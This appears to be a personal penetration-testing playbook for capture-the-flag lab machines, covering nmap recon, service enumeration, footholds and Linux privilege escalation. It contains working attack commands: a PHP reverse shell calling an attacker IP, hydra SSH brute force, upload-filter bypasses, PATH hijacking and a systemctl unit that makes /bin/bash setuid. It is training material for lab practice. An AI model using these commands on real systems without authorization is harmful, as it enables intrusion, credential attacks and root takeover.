# Offensive Methodology — Personal Playbook

Use this on EVERY box, in place of the room walkthrough.
You don't decide the path — you enumerate, and the box reveals the next step.
Built from: Pickle Rick, RootMe, Simple CTF, Basic Pentesting, Brooklyn 99, Vulnversity, Kenobi.

---

## The 5 phases (the map)
```
1. RECON        -> "what does the box expose?"      (nmap)
2. ENUMERATION  -> "what's inside each service?"    (90% of the work)
3. FOOTHOLD     -> "how do I get in?"               -> low-priv shell
4. PRIV ESC     -> "how do I become root/SYSTEM?"
5. WRITE-UP     -> document while you work
```
When lost → you are almost always in phase 2: **you haven't enumerated enough.**

---

## PHASE 1 — RECON

```bash
# quick: scripts + versions on default ports
nmap -sC -sV -oN nmap/initial <IP>

# full: every TCP port (do this too, don't trust the quick scan)
nmap -p- --min-rate 5000 -oN nmap/allports <IP>

# then -sC -sV only on the open ports found above
nmap -sC -sV -p <ports> -oN nmap/detailed <IP>
```

Read the output and ask:
- Which ports/services are open?
- **Unusual ports?** (SSH on 2222, web on 3333…) — note them, they matter later.
- A **version number** on any service? → that's an exploit lead (searchsploit).
- Services that allow **anonymous/guest** access? (FTP, SMB) → try first.

---

## PHASE 2 — ENUMERATION (per service)

### HTTP / HTTPS (80, 443, or odd ports)
```bash
# hidden pages/dirs
gobuster dir -u http://<IP>:<port> -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
# bigger wordlist if needed
gobuster dir -u http://<IP> -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php
```
Always, by hand:
- **View source** (Ctrl+U) → comments, usernames, hints.
- **/robots.txt** → hidden paths, passwords.
- Tech/version fingerprint: `whatweb http://<IP>`
- Look for: login pages, **upload forms**, admin panels, a CMS (WordPress/Joomla/CMS Made Simple).
- If a CMS/version → `searchsploit <cms>`, check for known CVE.

### FTP (21)
```bash
nc <IP> 21                 # read the banner -> software + version
ftp <IP>                   # try anonymous / blank password
#   inside: ls -la, get <file>, "passive" if listing hangs
```
- Anonymous allowed? → download everything, read notes/configs.
- Version? → `searchsploit <ftp software> <version>`  (e.g. ProFTPD 1.3.5 → mod_copy).

### SMB (139, 445)
```bash
smbclient -L //<IP>/ -N                    # list shares (anonymous)
smbclient //<IP>/<share> -N                # connect; ls, get <file>
enum4linux-ng -A <IP>                       # general enum
enum4linux-ng -R 100 <IP>                   # RID cycling -> usernames
nmap --script smb-enum-users -p445 <IP>     # alternative user enum
```
Look for: readable shares, files left behind (notes, keys, configs), **usernames**.

### NFS (111 rpcbind, 2049)
```bash
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount <IP>
showmount -e <IP>                           # what is exported
mkdir /mnt/x && sudo mount <IP>:/<export> /mnt/x
```
Look for: an export you can mount and read/write (used with mod_copy on Kenobi).

### SSH (22 or odd port)
- Note the port. Needs creds or a key.
- Weak-password hint somewhere? → brute force (hydra).
- Found a private key (id_rsa)? → `chmod 600 key; ssh -i key user@<IP> -p <port>`.

### Other / images / files
- Images on a site → **steganography**: `steghide extract -sf img.jpg` (blank pass first), or crack the passphrase: `stegseek img.jpg /usr/share/wordlists/rockyou.txt`.

---

## PHASE 3 — FOOTHOLD (patterns seen so far)

**A. Anonymous service leak** (FTP/SMB) → a note reveals a username + weak-password hint → brute force.

**B. Credential brute force (hydra)**
```bash
hydra -l <user> -P /usr/share/wordlists/rockyou.txt ssh://<IP> -t 16
# non-standard port: ssh://<IP>:2222
```
rockyou.txt = `/usr/share/wordlists/rockyou.txt`. SSH brute is slow → use -t 16/-t 4.

**C. File upload with filter bypass** (RootMe, Vulnversity)
- `.php` blocked? try `.phtml`, `.php3`, `.php4`, `.php5`, `.phar` → still runs as PHP.
- Upload a PHP reverse shell, then visit it under /uploads/ to trigger it.

**D. Command execution panel** (Pickle Rick) → run commands directly; if `cat` is filtered use `less`/`tail`/`head`/`grep`.

**E. Public exploit** (searchsploit) → version → known CVE (e.g. ProFTPD mod_copy SITE CPFR/CPTO).

### Reverse shell — the rules (learned the hard way on Vulnversity)
```bash
# listener on YOUR box
nc -lvnp 4444
```
- In the PHP shell, `$ip` = **YOUR attacker/tun0 IP** (NOT the target). This is the #1 mistake.
- Get your IP: `ip addr show tun0`.
- Prebuilt shell not found? make one:
  `<?php $sock=fsockopen("<ATTACKER_IP>",4444); $proc=proc_open("/bin/bash -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes); ?>`
- **Download/crack files on YOUR box, never on the target.** Each machine has its own filesystem.

### Stabilize a raw shell (ALWAYS do this first)
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'   # or python
export TERM=xterm
```
- Don't paste multi-line blocks into a raw shell — it mangles. Write files with repeated single-line echo + `>>`:
  ```
  echo 'line1' > /tmp/f
  echo 'line2' >> /tmp/f
  ```
- Never `cat`/`less` a binary → it breaks the terminal (`reset` to fix).

---

## PHASE 4 — PRIVILEGE ESCALATION (run these FIRST, every time)

```bash
id ; sudo -l                                  # what can I run as root?
find / -perm -u=s -type f 2>/dev/null         # SUID binaries
ls -la /home/*                                # other users' files, keys
cat /etc/crontab ; ls -la /etc/cron*          # scheduled jobs
uname -a                                      # kernel (last resort: kernel exploit)
```
Automate when you have a shell: upload & run **linpeas.sh** (keep it in ~/tools).

### The privesc vectors you already know
1. **Misconfigured sudo** → `sudo -l`
   - `(ALL) ALL` / `NOPASSWD: ALL` → `sudo su` / `sudo <anything>`.
   - A specific binary (vim, less, nano…) → look it up on **GTFOBins** (Sudo section).
     - vim:  `sudo vim -c ':!/bin/bash'`
     - less: `sudo less /etc/profile` then `!/bin/bash`
     - nano: GTFOBins recipe
2. **SUID binary** → `find / -perm -4000 2>/dev/null` → spot the anomaly (python, systemctl, a custom binary) → **GTFOBins** (SUID section).
   - python: `/usr/bin/python -c 'import os;os.setuid(0);os.system("/bin/bash")'`
   - systemctl: create a service that runs as root (see note below)
3. **PATH hijacking** (Kenobi) → a SUID binary calls a command WITHOUT absolute path (`strings <binary>` shows `curl`/`uname`…):
   ```bash
   cd /tmp
   echo '/bin/sh' > curl ; chmod 777 curl
   export PATH=/tmp:$PATH
   <the suid binary>          # it now runs YOUR "curl" as root
   ```
4. **Readable SSH key / credentials of another user** → copy the key, `chmod 600`, `ssh -i`.

### GTFOBins — the reflex
> SUID or sudo binary you don't recognise → open **gtfobins.github.io** → search the binary → pick the section matching your case (**SUID** or **Sudo**) → copy the recipe → put YOUR command in it.

### systemctl SUID recipe (Vulnversity)
```bash
echo '[Service]' > /tmp/x.service
echo 'Type=oneshot' >> /tmp/x.service
echo 'ExecStart=/bin/bash -c "chmod +s /bin/bash"' >> /tmp/x.service
systemctl link /tmp/x.service
systemctl start x.service          # unit NAME, not path. If enable --now fails, use start.
/bin/bash -p                        # -> root
```
(`enable` needs an `[Install]` + `WantedBy=` section; `start` does not.)

---

## PHASE 5 — WRITE-UP
Document WHILE you work (template per box). Record commands, findings, the "why" of each step, and lessons.

---

## WHEN YOU'RE STUCK (the checklist)
1. Did I scan **all** ports? (`nmap -p-`)
2. Did I enumerate **every** service, not just the web?
3. Did I view source / robots.txt / check anonymous access?
4. Any **version** I haven't run through `searchsploit`?
5. Got a shell but stuck on privesc? → `sudo -l`, SUID find, cron, other users' homes, linpeas.
6. A weird SUID binary? → `strings` it (PATH hijack?) + GTFOBins.
Being stuck almost always = **not enough enumeration.** Go back to phase 2.

---

## TOOLS QUICK REFERENCE
| Need | Tool |
| --- | --- |
| Port scan | nmap |
| Web dirs | gobuster / ffuf |
| Web fingerprint | whatweb |
| Exploit search | searchsploit |
| Brute force | hydra |
| SMB | smbclient, enum4linux-ng |
| Privesc recipes | GTFOBins (gtfobins.github.io) |
| Privesc auto | linpeas / pspy |
| Crack hash/key | john, hashcat |
| Stego | steghide, stegseek |
| Wordlists | /usr/share/wordlists/ (rockyou), /usr/share/seclists/ |
